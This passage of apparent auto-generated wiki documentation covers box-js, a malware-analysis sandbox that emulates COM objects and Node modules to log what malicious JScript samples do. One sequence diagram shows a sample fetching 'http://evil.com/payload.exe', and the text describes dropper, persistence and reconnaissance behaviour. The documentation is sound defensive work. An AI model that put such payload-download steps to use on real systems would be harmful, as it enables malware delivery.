- **`TaskFolderObject`**: Manages task registration (`RegisterTaskDefinition`) and task lookup (`GetTask`) [emulator/ScheduleService.js:4-26](). It logs IOC telemetry whenever a sample attempts to register or inspect a scheduled task [emulator/ScheduleService.js:23]().
- **`TaskObject` & `TaskTriggerObject`**: Emulate task configuration parameters including `Path`, `Arguments`, `WorkingDirectory`, triggers, and execution actions [emulator/ScheduleService.js:28-91]().

*Sources: [emulator/ScheduleService.js:1-115]*

---

# Page: Network and Document Objects

# Network and Document Objects

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [emulator/DOM.js](emulator/DOM.js)
- [emulator/InternetExplorerApplication.js](emulator/InternetExplorerApplication.js)
- [emulator/ShellApplication.js](emulator/ShellApplication.js)
- [emulator/WindowsInstaller.js](emulator/WindowsInstaller.js)
- [emulator/WordApplication.js](emulator/WordApplication.js)
- [emulator/XMLHTTP.js](emulator/XMLHTTP.js)
- [emulator/XSLTemplate.js](emulator/XSLTemplate.js)

</details>



This page covers the emulation of network-related COM objects, XML/DOM manipulation engines, shell integrations, and office or installer application interfaces within the `box-js` emulation layer. These components allow malicious JScript samples to fetch payloads, interact with browser or shell automation objects, parse XML/XSL data, and manipulate virtual documents.

---

## 1. Overview of Network and Document Emulation

Malicious scripts frequently leverage COM components like `MSXML2.XMLHTTP` or `WinHttp.WinHttpRequest.5.1` to download additional staging payloads (`.exe`, `.dll`, or secondary scripts) from Command and Control (C2) servers. They also utilize objects like `Shell.Application`, `InternetExplorer.Application`, `Word.Application`, and `WindowsInstaller.Installer` to execute files, automate application behavior, or parse structured payloads.

`box-js` mocks these interfaces inside the `emulator/` directory, logging URLs, tracking IOCs via `lib.js`, and returning safe fallback or dynamically fetched responses.

```mermaid
graph TD
    Script["Malicious JScript Sample"] -->|Creates via ActiveXObject| Registry["ActiveX Factory"]
    Registry -->|XMLHTTP / WinHttpRequest| XMLHTTP["emulator/XMLHTTP.js"]
    Registry -->|Shell.Application| ShellApp["emulator/ShellApplication.js"]
    Registry -->|InternetExplorer.Application| IEApp["emulator/InternetExplorerApplication.js"]
    Registry -->|XSLTemplate| XSL["emulator/XSLTemplate.js"]
    Registry -->|Word.Application| Word["emulator/WordApplication.js"]
    Registry -->|WindowsInstaller.Installer| Installer["emulator/WindowsInstaller.js"]
    Registry -->|DOM/XML Nodes| DOM["emulator/DOM.js"]

    XMLHTTP -->|lib.fetchUrl & logIOC| Artifacts["IOCs & URLs"]
    ShellApp -->|lib.runShellCommand| Artifacts
    IEApp -->|logUrl & logIOC| Artifacts
    Word -->|logIOC| Artifacts
    Installer -->|logIOC| Artifacts

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
    classDef component fill:#f9f9f9,stroke:#333,stroke-width:1px;
    class Script,Registry,XMLHTTP,ShellApp,IEApp,XSL,Word,Installer,DOM,Artifacts component;
```
*Sources: `emulator/XMLHTTP.js`, `emulator/ShellApplication.js`, `emulator/DOM.js`, `emulator/WindowsInstaller.js`, `emulator/InternetExplorerApplication.js`, `emulator/XSLTemplate.js`, `emulator/WordApplication.js`*

---

## 2. XMLHTTP and WinHttpRequest Emulation (`XMLHTTP.js`)

The `XMLHTTP` emulator handles requests made via objects like `MSXML2.XMLHTTP`, `MSXML2.ServerXMLHTTP`, and `WinHttp.WinHttpRequest.5.1`.

### Key Functions and Data Flow

*   **`open(method, url)`**: [emulator/XMLHTTP.js:15-38]() normalizes protocol-relative URLs (`//` to `http://`), logs the accessed URL using `lib.logUrl()`, and records an Indicator of Compromise via `lib.logIOC()`. It also implements an infinite loop protection check (`argv["limit-file-checks"]`) which exits if a script makes more than 100 identical consecutive requests [emulator/XMLHTTP.js:31-36]().
*   **`setRequestHeader(key, val)`**: [emulator/XMLHTTP.js:40-44]() strips trailing colons and stores request headers in `this.headers`.
*   **`send(data)`**: [emulator/XMLHTTP.js:51-92]() dispatches the request using `lib.fetchUrl()` if network downloads are permitted or faked via `argv["fake-download"]` / `argv.download`. It populates `this.responsebody`, `this.responsetext`, and `this.responseheaders`, then invokes `this.onreadystatechange()`.

```mermaid
sequenceDiagram
    participant Script as JScript
    participant XMLHTTP as emulator/XMLHTTP.js
    participant Lib as lib.js

    Script->>XMLHTTP: open("GET", "http://evil.com/payload.exe")
    XMLHTTP->>Lib: logUrl('XMLHTTP', url)
    XMLHTTP->>Lib: logIOC("XMLHTTP", {...}, msg)
    Script->>XMLHTTP: setRequestHeader("User-Agent", "...")
    Script->>XMLHTTP: send()
    XMLHTTP->>Lib: fetchUrl(method, url, headers, data)
    Lib-->>XMLHTTP: response (body, headers)
    XMLHTTP->>Script: onreadystatechange() callback
    Script->>XMLHTTP: responsetext / responsebody
```
*Sources: `emulator/XMLHTTP.js`*

---

## 3. DOM and Virtual XML Nodes (`DOM.js`)

The `DOM.js` module provides lightweight proxy-based emulation for XML DOM nodes manipulated by scripts using `ActiveXObject("MSXML2.DOMDocument")`.

### Implementation Details

*   **`VirtualDOMTag(name)`**: [emulator/DOM.js:3-5]() creates a base tag object holding the tag name.
*   **Proxy Handler**: [emulator/DOM.js:9-21]() intercepts property accesses (case-insensitively). 
    *   Requests for `nodeTypedValue` check whether `target.dataType` is `bin.base64`. If so, it returns a `Buffer` decoded from `target.text`; otherwise, it returns `target.text` [emulator/DOM.js:13-15]().
    *   Unimplemented node properties trigger `lib.kill()` to flag missing coverage [emulator/DOM.js:18]().

```mermaid
graph LR
    DOMNode["DOM Document Node"] -->|Property Access: nodeTypedValue| Proxy["DOM.js Proxy"]
    Proxy -->|dataType == 'bin.base64'| Buffer["Return Decoded Buffer"]
    Proxy -->|Standard Text| Text["Return target.text"]
    Proxy -->|Unknown Property| Kill["lib.kill()"]

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
    classDOMNode,Proxy,Buffer,Text,Kill default;
```
*Sources: `emulator/DOM.js`*

---

## 4. Shell and Application Automation Objects

Malicious scripts frequently automate Windows applications to execute payloads or traverse shell namespaces. `box-js` implements stubs for several key automation objects:

### ShellApplication (`ShellApplication.js`)
*   **`shellexecute(file, args, dir)`**: [emulator/ShellApplication.js:4-8]() delegates directly to `lib.runShellCommand()` to log and safely sandbox command execution.
*   **`namespace(folder)`**: [emulator/ShellApplication.js:11-24]() resolves well-known CSIDL folders (such as the Startup folder `7`) to fake paths (`C:\Users\MyUsername\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\StartUp`).
*   **`windows()`**: [emulator/ShellApplication.js:26-45]() mocks open shell windows, exposing nested `Document.Application.ShellExecute` references often used by sophisticated obfuscated droppers [emulator/ShellApplication.js:30-41]().

### InternetExplorerApplication (`InternetExplorerApplication.js`)
*   **`navigate(url)`**: [emulator/InternetExplorerApplication.js:4-7]() logs navigation events via `lib.logUrl()` and records an IOC [emulator/InternetExplorerApplication.js:5-6]().
*   **Properties**: Exposes default browser states such as `busy = false`, `readystate = 4`, and a stubbed `document.documentElement.outerText` [emulator/InternetExplorerApplication.js:8-14]().

### WordApplication (`WordApplication.js`)
*   **`documents.Open(path)`**: [emulator/WordApplication.js:5-9]() records an IOC and logs the document path when a script attempts to open a Word document via OLE automation.

### WindowsInstaller (`WindowsInstaller.js`)
*   **`installproduct(url)` / `openpackage(url)`**: [emulator/WindowsInstaller.js:7-15]() logs remote MSI installations and records IOCs for installer-based infection vectors.

### XSLTemplate (`XSLTemplate.js`)
*   **`createprocessor()`**: [emulator/XSLTemplate.js:5-9]() returns a stubbed processor object with a no-op `transform()` method to prevent runtime exceptions when scripts perform client-side XSL transformations.

```mermaid
graph TD
    AppObj["ActiveXObject instantiation"] -->|Shell.Application| Shell["emulator/ShellApplication.js"]
    AppObj -->|InternetExplorer.Application| IE["emulator/InternetExplorerApplication.js"]
    AppObj -->|Word.Application| Word["emulator/WordApplication.js"]
    AppObj -->|WindowsInstaller.Installer| Installer["emulator/WindowsInstaller.js"]
    AppObj -->|MSXML2.XSLTemplate| XSL["emulator/XSLTemplate.js"]

    Shell -->|runShellCommand / Namespace| SafeShell["Virtualized Shell Environment"]
    IE -->|logUrl / logIOC| Artifacts["IOC / URL Logs"]
    Word -->|logIOC| Artifacts
    Installer -->|logIOC| Artifacts
    XSL -->|Transform Stub| SafeXSL["No-op Processor"]

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
    class AppObj,Shell,IE,Word,Installer,XSL,SafeShell,Artifacts,SafeXSL default;
```
*Sources: `emulator/ShellApplication.js`, `emulator/InternetExplorerApplication.js`, `emulator/WordApplication.js`, `emulator/WindowsInstaller.js`, `emulator/XSLTemplate.js`*

---

## 5. Summary Table of Network and Document Emulators

| Emulator File | COM / ProgID / Object | Key Methods / Properties | Purpose in Sandbox |
| :--- | :--- | :--- | :--- |
| `emulator/XMLHTTP.js` | `MSXML2.XMLHTTP`, `WinHttp.WinHttpRequest.5.1` | `open`, `send`, `setRequestHeader` | Intercepts HTTP requests, fetches payloads, logs C2 URLs. |
| `emulator/DOM.js` | `MSXML2.DOMDocument` | `nodeTypedValue` | Parses XML nodes and decodes Base64 binary streams. |
| `emulator/ShellApplication.js` | `Shell.Application` | `ShellExecute`, `Namespace`, `Windows` | Emulates shell execution and folder path lookups. |
| `emulator/InternetExplorerApplication.js` | `InternetExplorer.Application` | `Navigate`, `Document` | Mocks IE automation and document structure. |
| `emulator/WordApplication.js` | `Word.Application` | `Documents.Open`, `Quit` | Captures OLE automation calls opening malicious Word docs. |
| `emulator/WindowsInstaller.js` | `WindowsInstaller.Installer` | `InstallProduct`, `OpenPackage` | Logs remote MSI package downloads and installations. |
| `emulator/XSLTemplate.js` | `MSXML2.XSLTemplate` | `CreateProcessor` | Stubs XSL transformation processors. |

*Sources: `emulator/XMLHTTP.js`, `emulator/DOM.js`, `emulator/ShellApplication.js`, `emulator/InternetExplorerApplication.js`, `emulator/WordApplication.js`, `emulator/WindowsInstaller.js`, `emulator/XSLTemplate.js`*

---

# Page: JScript Collections and Helpers

# JScript Collections and Helpers

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [emulator/ADODBConnection.js](emulator/ADODBConnection.js)
- [emulator/ADODBRecordSet.js](emulator/ADODBRecordSet.js)
- [emulator/ArrayList.js](emulator/ArrayList.js)
- [emulator/BinaryFormatter.js](emulator/BinaryFormatter.js)
- [emulator/Dictionary.js](emulator/Dictionary.js)
- [emulator/Enumerator.js](emulator/Enumerator.js)
- [emulator/RegExp.js](emulator/RegExp.js)
- [emulator/ScheduleService.js](emulator/ScheduleService.js)
- [emulator/WBEMScriptingSWBEMLocator.js](emulator/WBEMScriptingSWBEMLocator.js)

</details>



## Purpose and Scope

This page documents the emulation layer components responsible for native scripting and data structures (`Scripting.Dictionary`, `Enumerator`, `VBScript.RegExp`), common storage/database objects (`ADODB.Connection`, `ADODB.RecordSet`), serialization helpers (`System.Runtime.Serialization.Formatters.Binary.BinaryFormatter`, `System.Collections.ArrayList`), and extended system utilities (`Schedule.Service` and `WBEMScripting.SWBEMLocator`). Malicious JScript and VBScript samples frequently leverage these collection types, serialization wrappers, and data access objects to manage unpacked payloads, execute WQL/WMI reconnaissance queries, or orchestrate persistence through scheduled tasks. 

Box-js implements lightweight stubs and JavaScript/Node.js proxies for these entities, logging Indicators of Compromise (IOCs) when necessary and enabling samples to run without throwing reference errors.

---

## Scripting Collections and Enumeration

JScript and VBScript rely on specific collection wrappers (`Scripting.Dictionary` and `Enumerator`) to handle key-value data storage and sequential collection iteration. Box-js replicates these COM components using native JavaScript objects and classes wrapped via `lib.proxify`.

### Scripting.Dictionary
The `Scripting.Dictionary` component provides a key-value store. It is implemented in `emulator/Dictionary.js` [emulator/Dictionary.js:1-23]() and exported as a proxied constructor:
* `add(key, value)`: Stores a value under the given key in the internal dictionary object `this.dictionary` [emulator/Dictionary.js:7-9]().
* `item(key)`: Retrieves the value associated with `key` [emulator/Dictionary.js:10]().
* `items()`: Returns an array containing all values stored in the dictionary [emulator/Dictionary.js:11-17]().
* `exists(key)`: Checks whether a given key is defined in the dictionary [emulator/Dictionary.js:18-20]().

```mermaid
graph TD
    A["Script Sample"] -->|"new ActiveXObject('Scripting.Dictionary')"| B[Dictionary.js]
    B --> C["add(key, value)"]
    B --> D["item(key)"]
    B --> E["exists(key)"]
    B --> F["items()"]
    C --> G["Internal dictionary {}"]
    D --> G
    E --> G
    F --> G

    sub5["Sources: emulator/Dictionary.js"]
    style sub5 fill:none,stroke:none
```
Sources: [emulator/Dictionary.js:1-23]()

### Enumerator
The `Enumerator` helper wraps JavaScript arrays to emulate the COM `Enumerator` interface used to iterate over collections in JScript. Defined in `emulator/Enumerator.js` [emulator/Enumerator.js:1-23](), it tracks internal index state:
* `atEnd()`: Returns `true` if the current index has reached the array length [emulator/Enumerator.js:11-13]().
* `item()`: Returns the element at the current index [emulator/Enumerator.js:14-16]().
* `moveFirst()`: Resets the index pointer to `0` [emulator/Enumerator.js:17-19]().
* `moveNext()`: Increments the index pointer by `1` [emulator/Enumerator.js:20-22]().

```mermaid
graph TD
    A["JScript Sample"] -->|"new Enumerator(collection)"| B[Enumerator.js]
    B --> C["atEnd()"]
    B --> D["item()"]
    B --> E["moveNext()"]
    B --> F["moveFirst()"]

    sub6["Sources: emulator/Enumerator.js"]
    style sub6 fill:none,stroke:none
```
Sources: [emulator/Enumerator.js:1-23]()

---

## Regular Expressions (`VBScript.RegExp`)

Malicious scripts frequently employ regular expressions to parse command-line arguments, obfuscated URLs, or payload chunks. Box-js provides an emulation shim for `VBScript.RegExp` in `emulator/RegExp.js` [emulator/RegExp.js:1-23]():
* Properties: `Pattern`, `Global`, and `IgnoreCase` [emulator/RegExp.js:4-6]().
* Methods: `test()` and `execute()` throw "Not Implemented!" stubs unless overridden or unimplemented [emulator/RegExp.js:8-14](); `replace(s, repl)` instantiates a native JavaScript `RegExp` with the global flag and performs string replacement [emulator/RegExp.js:16-20]().

```mermaid
graph TD
    A["Malicious Sample"] -->|"new ActiveXObject('VBScript.RegExp')"| B[RegExp.js]
    B --> C["Pattern / Global / IgnoreCase"]
    B --> D["replace(s, repl)"]
    D --> E["Native JavaScript String.replace()"]

    sub7["Sources: emulator/RegExp.js"]
    style sub7 fill:none,stroke:none
```
Sources: [emulator/RegExp.js:1-23]()

---

## Data Access Objects (`ADODB`)

Database and data stream components like `ADODB.Connection` and `ADODB.RecordSet` are frequently used by droppers to execute database queries or manage binary streams containing unpacked shellcode or secondary payloads.

### ADODB.Connection
Defined in `emulator/ADODBConnection.js` [emulator/ADODBConnection.js:1-40](), `ADODBConnection` logs connection parameters and queries as IOCs when `.open()` is called [emulator/ADODBConnection.js:8-10](). It uses a custom Proxy handler to capture property reads and writes, killing execution or returning buffer metadata (`size`, `length`, `readtext`) for unknown properties [emulator/ADODBConnection.js:19-40]().

### ADODB.RecordSet
Defined in `emulator/ADODBRecordSet.js` [emulator/ADODBRecordSet.js:1-131](), `ADODBRecordSet` emulates tabular data records using an internal `Map` (`this._fields`) and navigation methods (`movefirst`, `movelast`, `movenext`, `moveprevious`) [emulator/ADODBRecordSet.js:52-78](). 
* The `fields` collection proxy supports `.append()` to add binary chunks or text fields [emulator/ADODBRecordSet.js:88-94]().
* `ProxiedField` handles binary stream operations like `.appendchunk()` (which concatenates buffers using `Buffer.concat`) and `.getchunk()` [emulator/ADODBRecordSet.js:25-50]().

```mermaid
graph TD
    A["Dropper Sample"] -->|"new ActiveXObject('ADODB.RecordSet')"| B[ADODBRecordSet.js]
    B --> C["fields.append(name, type, ...)"]
    B --> D["ProxiedField.appendchunk(chunk)"]
    D --> E["Node.js Buffer.concat()"]
    B --> F["Navigation: movefirst / movenext"]

    sub8["Sources: emulator/ADODBRecordSet.js"]
    style sub8 fill:none,stroke:none
```
Sources: [emulator/ADODBRecordSet.js:1-131]()

---

## Serialization and Collections Stubs

Box-js implements stubs for .NET/CLR serialization and collection classes frequently instantiated inside hostile scripts running under script controls or mixed environments:

* **ArrayList** (`emulator/ArrayList.js`): Provides a proxied stub for `System.Collections.ArrayList` [emulator/ArrayList.js:1-7]().
* **BinaryFormatter** (`emulator/BinaryFormatter.js`): Provides a stub for `System.Runtime.Serialization.Formatters.Binary.BinaryFormatter`, returning stream data on `.deserialize()` and `.deserialize_2()` [emulator/BinaryFormatter.js:1-14]().

```mermaid
graph TD
    A["Script Sample"] -->|"System.Collections.ArrayList"| B[ArrayList.js]
    A -->|"System.Runtime.Serialization...BinaryFormatter"| C[BinaryFormatter.js]
    C --> D["deserialize(stream)"]

    sub9["Sources: emulator/ArrayList.js, emulator/BinaryFormatter.js"]
    style sub9 fill:none,stroke:none
```
Sources: [emulator/ArrayList.js:1-7](), [emulator/BinaryFormatter.js:1-14]()

---

## System Reconnaissance and Task Management Helpers

To evade sandbox environments that lack expected system telemetry or task structures, box-js includes comprehensive stubs for WMI locator services and the Windows Task Scheduler.

### WMI Locator (`WBEMScripting.SWBEMLocator`)
Defined in `emulator/WBEMScriptingSWBEMLocator.js` [emulator/WBEMScriptingSWBEMLocator.js:1-155](), this module simulates WMI queries and operating system reconnaissance:
* Supports `--fake-language` configuration (`spanish`, `english`, `portuguese`), mapping them to LCIDs like `1033` (US English) [emulator/WBEMScriptingSWBEMLocator.js:5-22]().
* Provides mock OS instances (`_fake_win32_operatingsystem`), processors, and computer systems [emulator/WBEMScriptingSWBEMLocator.js:26-112]().
* `VirtualSWBEMServices.execquery(query)` parses WQL queries, logs IOCs, and returns relevant fake tables (e.g., `Win32_OperatingSystem`, `Win32_Processor`, `Win32_ComputerSystem`) [emulator/WBEMScriptingSWBEMLocator.js:128-135]().

```mermaid
graph TD
    A["Recon Sample"] -->|"GetObject('winmgmts:')"| B[WBEMScriptingSWBEMLocator.js]
    B --> C["connectserver()"]
    C --> D["VirtualSWBEMServices"]
    D --> E["execquery(query)"]
    E --> F["_fake_win32_operatingsystem"]
    E --> G["_fake_win32_processor"]
    E --> H["_fake_win32_computersystem"]

    sub10["Sources: emulator/WBEMScriptingSWBEMLocator.js"]
    style sub10 fill:none,stroke:none
```
Sources: [emulator/WBEMScriptingSWBEMLocator.js:1-155]()

### Task Scheduler (`Schedule.Service`)
Defined in `emulator/ScheduleService.js` [emulator/ScheduleService.js:1-114](), `ScheduleService` emulates the Windows Task Scheduler COM interface (`Schedule.Service`):
* `getfolder(root)` returns `TaskFolderObject`, which manages registered tasks (`RegisterTaskDefinition`, `GetTask`) [emulator/ScheduleService.js:4-26, 104-107]().
* `newtask()` instantiates a `TaskObject` allowing samples to define task paths, arguments, working directories, triggers, and execution parameters while logging IOCs [emulator/ScheduleService.js:46-91, 109-112]().

```mermaid
graph TD
    A["Persistence Script"] -->|"new ActiveXObject('Schedule.Service')"| B[ScheduleService.js]
    B --> C["connect()"]
    B --> D["getfolder(root)"]
    B --> E["newtask()"]
    E --> F["TaskObject"]
    F --> G["RegisterTaskDefinition()"]
    G --> H["Logs Task IOCs"]

    sub11["Sources: emulator/ScheduleService.js"]
    style sub11 fill:none,stroke:none
```
Sources: [emulator/ScheduleService.js:1-114]()

---

## Summary of Emulated Collections & Helpers

| Component Name | File Path | Primary Purpose |
| -------------- | --------- | --------------- |
| `Scripting.Dictionary` | `emulator/Dictionary.js` | Key-value data storage and lookup. |
| `Enumerator` | `emulator/Enumerator.js` | Sequential iteration over JScript arrays/collections. |
| `VBScript.RegExp` | `emulator/RegExp.js` | Regular expression pattern matching and replacement. |
| `ADODB.Connection` | `emulator/ADODBConnection.js` | Database connectivity and query execution logging. |
| `ADODB.RecordSet` | `emulator/ADODBRecordSet.js` | Tabular data manipulation and binary chunk streaming (`appendchunk`). |
| `ArrayList` | `emulator/ArrayList.js` | Stub for .NET list collections. |
| `BinaryFormatter` | `emulator/BinaryFormatter.js` | Stub for .NET object graph deserialization. |
| `SWBEMLocator` | `emulator/WBEMScriptingSWBEMLocator.js` | WMI service connection, WQL query handling, and OS recon simulation. |
| `Schedule.Service` | `emulator/ScheduleService.js` | Scheduled task definition, folder management, and persistence emulation. |

Sources: [emulator/Dictionary.js:1-23](), [emulator/Enumerator.js:1-23](), [emulator/RegExp.js:1-23](), [emulator/ADODBConnection.js:1-40](), [emulator/ADODBRecordSet.js:1-131](), [emulator/ArrayList.js:1-7](), [emulator/BinaryFormatter.js:1-14](), [emulator/WBEMScriptingSWBEMLocator.js:1-155](), [emulator/ScheduleService.js:1-114]()

---

# Page: Browser/HTA Boilerplate Environment

# Browser/HTA Boilerplate Environment

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [boilerplate.js](boilerplate.js)
- [require_override.js](require_override.js)

</details>



## Purpose and Scope

When `box-js` analyzes HTML Applications (HTAs), browser-targeted HTML files, or Node.js-based malicious scripts, the standard sandbox environment must be extended to support web and Node APIs. Because `box-js` executes synchronously in a Node.js runtime, it prepends a comprehensive boilerplate script (`boilerplate.js`) and intercepts Node's module loading mechanism (`require_override.js`) [boilerplate.js:1-215](), [require_override.js:1-52](). 

This page provides a high-level overview of how these environments are emulated. For detailed implementation specifics, refer to the child pages:
- [DOM, Window and HTA Emulation](#4.1)
- [Node Module Overrides and Network Stubs](#4.2)

```mermaid
graph TD
    A["SampleInput"] --> B["sandboxSetup"]
    B --> C["boilerplate.js"]
    B --> D["require_override.js"]
    C --> E["DOM_Window_HTA_Emulation"]
    D --> F["Node_Module_Overrides"]

    subgraph "Boilerplate Layer"
        C
        D
    end
    
    subgraph "Target Emulation"
        E
        F
    end
```
Sources: `boilerplate.js:1-215`, `require_override.js:1-53`

---

## 4.1 DOM, Window and HTA Emulation

For browser-targeted and HTA samples, scripts expect a complete Document Object Model (DOM), window context, navigation objects, and HTA-specific components. The boilerplate initializes global stubs for `window`, `document`, `navigator`, `location`, and fake DOM elements. It intercepts operations like `innerHTML` and `document.write`, handles dynamic click handlers, and processes embedded script extraction via `extractJSFromHTA` [boilerplate.js:1-166]().

Additionally, the boilerplate includes synchronous implementations of browser-native classes that are normally asynchronous in real browsers, such as a synchronous `Blob` implementation, `Enumerator` and `VBArray` collection helpers, and wrapped decoding functions (`decodeURIComponent`) that automatically log indicators of compromise (IOCs) when suspicious URLs or base64 blobs are decoded [boilerplate.js:128-211]().

For details, see [DOM, Window and HTA Emulation](#4.1).

Sources: `boilerplate.js:1-215`

---

## 4.2 Node Module Overrides and Network Stubs

Many modern malware samples written in JavaScript target Node.js environments or bundle common Node modules. To securely execute these scripts without allowing real system compromise or outbound network traffic, `box-js` overrides the global `require()` function via `require_override.js` [require_override.js:1-52]().

The module override layer intercepts calls to core and third-party packages—such as `child_process`, `fs`, `http`, `net`, `axios`, `socket.io-client`, and `node-machine-id`—redirecting them to controlled sandbox stubs [require_override.js:3-43](). Furthermore, network primitives like `XMLHttpRequest`, `fetch`, local storage helpers, and `URL` objects are stubbed to capture network requests and data manipulation safely.

```mermaid
graph TD
    subgraph "Node_Module_Overrides"
        REQ["require(arg)"] --> CHK{"Is overridden?"}
        CHK -->|Yes| STUB["Return Sandbox Stub"]
        CHK -->|No| ORIG["_origRequire(arg)"]
        
        STUB --> CP["child_process (_execSync, _spawn, _fork)"]
        STUB --> FS["fs (_writeFileSync, _existsSync)"]
        STUB --> NET["net / http / axios / socket.io"]
    end
```
Sources: `require_override.js:1-53`

For details, see [Node Module Overrides and Network Stubs](#4.2).

Sources: `require_override.js:1-53`

---

# Page: DOM, Window and HTA Emulation

# DOM, Window and HTA Emulation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [boilerplate.js](boilerplate.js)
- [require_override.js](require_override.js)

</details>



This section covers the browser and HTML Application (HTA) boilerplate environment established by `box-js` to safely execute browser-targeted JScript and JavaScript samples. It details how DOM objects, window properties, network stubs, and Node module overrides are emulated synchronously within the sandbox.

---

## 1. Browser Environment and Global Boilerplate Initialization

When executing scripts targeted at Internet Explorer, HTA containers, or web browsers, `box-js` injects a prepended boilerplate environment. This environment implements synchronous shims for browser and Node APIs that would otherwise fail or run asynchronously in a standard Node.js runtime.

Key components initialized in the boilerplate include HTML parsing dependencies (`node-html-parser`), cryptographic shims using Node's `crypto.webcrypto` and `crypto` modules, and global event structures [boilerplate.js:1-13]().

To handle string decoding and identify potential indicators of compromise (IOCs) or obfuscated URLs/payloads, `decodeURIComponent` is wrapped [boilerplate.js:14-18](). The wrapper inspects decoded strings for URLs or base64-encoded blobs, logging them via `logUrl()` and `logIOC()` if new patterns are discovered [boilerplate.js:20-55]().

```mermaid
graph TD
    A["CallerScript"] -->|Calls| B["decodeURIComponent"]
    B --> C["boilerplate.js:_super"]
    C --> D{"Contains URL or Base64?"}
    D -- Yes --> E["logUrl() / logIOC()"]
    D -- No --> F["Return Decoded String"]
    E --> F

    sub: "Code Entity Space"
    style A fill:none,stroke:none
    style B fill:none,stroke:none
    style C fill:none,stroke:none
    style D fill:none,stroke:none
    style E fill:none,stroke:none
    style F fill:none,stroke:none
```
*Figure 1: Data flow of the wrapped `decodeURIComponent` function intercepting URLs and Base64 payloads.*

**Sources:**
- `boilerplate.js`: [boilerplate.js:1-57]()

---

## 2. Event Handling and Synchronous Blob Emulation

Browser event listeners often alter DOM state during execution. To support this without full asynchronous event loops, `box-js` maintains a collection of saved event listener callbacks (`listenerCallbacks`) and provides a `dummyEvent` object [boilerplate.js:8-126](). The `dummyEvent` mock implements standard properties (`bubbles`, `cancelable`, `target`, `timeStamp`, `type`, `key`) and dummy methods (`stopPropagation()`, `preventDefault()`) [boilerplate.js:60-125]().

Additionally, because real `Blob` implementations are asynchronous whereas `box-js` executes synchronously, a custom synchronous `Blob` class is injected into `Object.prototype.Blob` [boilerplate.js:128-166](). It accepts byte arrays, strings, or typed arrays, flattens them, and constructs an internal string representation for immediate synchronous inspection [boilerplate.js:132-155]().

Collection helpers such as `Enumerator` and `VBArray` are also defined in this layer to support JScript collection iteration idioms commonly found in legacy scripts [boilerplate.js:168-206]().

```mermaid
graph TD
    subgraph "Boilerplate Runtime"
        A["boilerplate.js:Blob"] -->|Flatten & Convert| B["boilerplate.js:Blob.data"]
        C["boilerplate.js:Enumerator"] -->|Iterate Collection| D["Enumerator.item()"]
        E["boilerplate.js:dummyEvent"] -->|Simulate Event| F["Event Handlers"]
    end
```
*Figure 2: Component relationships for synchronous collections and event mocking.*

**Sources:**
- `boilerplate.js`: [boilerplate.js:8-206]()

---

## 3. Node Module Overrides and API Interception

To prevent malicious scripts from interacting with the real host system through Node.js built-in modules or third-party packages, `require_override.js` intercepts calls to `require()` [require_override.js:3-52](). 

The `require()` override maps requested module names to sandboxed stubs or proxied functions:
* **`child_process`**: Redirects `execSync`, `spawn`, `fork`, and `exec` to emulated handlers (`_execSync`, `_spawn`, `_fork`) [require_override.js:9-14]().
* **`http` & `net`**: Routes connection creation, socket management, and server creation through network stubs (`_http`, `_createConnection`, `_Socket`, `_createServer`) [require_override.js:15-20]().
* **`axios` & `socket.io-client`**: Stubs HTTP requests and WebSocket client connections [require_override.js:23-27]().
* **`fs`**: Intercepts synchronous file operations (`writeFileSync`, `mkdirSync`, `existsSync`, `statSync`) [require_override.js:37-42]().
* **`node-machine-id`**: Mocks hardware fingerprinting functions (`machineId`, `machineIdSync`) [require_override.js:30-33]().

If an unknown module is requested, the override catches the failure, logs a warning via `lib.error()`, and returns an empty module object to prevent execution crashes [require_override.js:45-51]().

```mermaid
graph TD
    A["Script require(arg)"] --> B["require_override.js:require(arg)"]
    B --> C{"arg in overrides?"}
    C -- Yes --> D["Return Stubbed Module"]
    C -- No --> E["_origRequire(arg)"]
    E --> F{"Throws Error?"}
    F -- Yes --> G["lib.error() & Return {}"]
    F -- No --> H["Return Real Module"]

    sub: "Code Entity Space"
    style A fill:none,stroke:none
    style B fill:none,stroke:none
    style C fill:none,stroke:none
    style D fill:none,stroke:none
    style E fill:none,stroke:none
    style F fill:none,stroke:none
    style G fill:none,stroke:none
    style H fill:none,stroke:none
```
*Figure 3: Interception flow within the custom `require()` override implementation.*

**Sources:**
- `require_override.js`: [require_override.js:1-52]()

---

# Page: Node Module Overrides and Network Stubs

# Node Module Overrides and Network Stubs

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [boilerplate.js](boilerplate.js)
- [require_override.js](require_override.js)

</details>



This section covers the technical implementation of module interception and global environment stubs provided by `require_override.js` and `boilerplate.js`. These components allow Node.js-based scripts, HTA/browser samples, and malicious Node payloads executed within `box-js` to safely interact with a controlled, synchronous emulation layer instead of performing actual host-system operations or making live network requests.

---

## 1. The `require()` Interception Mechanism (`require_override.js`)

When a script running inside the sandbox attempts to load external dependencies using Node's `require()` function, standard module loading is intercepted by a custom `require()` wrapper defined in `require_override.js`. This mechanism maps standard Node core modules and third-party libraries to safe, instrumented stubs or returns empty objects to neutralize malicious logic.

The custom `require` function checks an `overrides` dictionary containing pre-configured stubs for modules such as `child_process`, `fs`, `http`, `net`, `axios`, `socket.io-client`, and others [require_override.js:3-43](). If a requested module is not found in the override dictionary, it falls back to the original `_origRequire(arg)`. If that also fails, it logs a warning and returns an empty object [require_override.js:45-51]().

```mermaid
graph TD
    A["ScriptCallRequire"] --> B["require(arg)"]
    B --> C{{"overrides[arg] defined?"}}
    C -->|Yes| D["ReturnStubbedModule"]
    C -->|No| E["_origRequire(arg)"]
    E --> F{{"ModuleExists?"}}
    F -->|Yes| G["ReturnOriginalModule"]
    F -->|No| H["LogWarningAndReturnEmptyObject"]

    subgraph CodeSpace ["Code Entity Space"]
        B["require(arg) require_override.js:3"]
        C["overrides require_override.js:8"]
        E["_origRequire require_override.js:46"]
    end
```
*Diagram 1: Flow of module resolution through `require_override.js`.*

**Sources:**
- `require_override.js:1-52`

---

## 2. Process and File System Overrides

Malicious scripts frequently attempt to spawn child processes or manipulate files on disk. The override layer neutralizes these capabilities by routing them through emulated handlers.

### Process Execution (`child_process`)
